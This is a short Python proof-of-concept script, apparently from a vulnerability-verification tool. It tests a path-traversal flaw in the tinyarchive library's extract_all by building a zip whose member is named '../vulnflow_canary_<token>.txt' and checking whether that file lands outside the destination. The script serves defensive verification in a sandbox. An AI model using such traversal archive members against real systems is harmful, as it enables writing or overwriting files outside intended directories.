"""VulnFlow PoC for finding 6267191dddda3d10 (CWE-22 at tinyarchive/__init__.py:15).

Canary: an archive whose single member is named '../vulnflow_canary_<token>.txt'.
Reproduced if extracting into /tmp/work/dest creates the canary file in /tmp/work,
i.e. outside the destination directory. Nothing else is touched. Runs only inside the
VulnFlow sandbox (no network, read-only root, in-memory /tmp).
Assumed signature: extract_all(archive_path, dest_dir) -- edit the call if it differs.
"""
import os
import secrets
import sys
import zipfile

from tinyarchive import extract_all as target

token = secrets.token_hex(8)
work = "/tmp/work"
dest = os.path.join(work, "dest")
os.makedirs(dest, exist_ok=True)
archive = os.path.join(work, "canary.zip")
member = f"../vulnflow_canary_{token}.txt"
with zipfile.ZipFile(archive, "w") as z:
    z.writestr(member, token)

try:
    target(archive, dest)
except Exception as exc:  # a fixed version is expected to refuse the member
    print(f"VULNFLOW_RESULT not_reproduced rejected: {type(exc).__name__}: {exc}")
    sys.exit(1)

escaped = os.path.join(work, f"vulnflow_canary_{token}.txt")
if os.path.isfile(escaped) and open(escaped).read() == token:
    print(f"VULNFLOW_RESULT reproduced canary written outside dest: {escaped}")
    sys.exit(0)
print("VULNFLOW_RESULT not_reproduced canary stayed inside dest")
sys.exit(1)
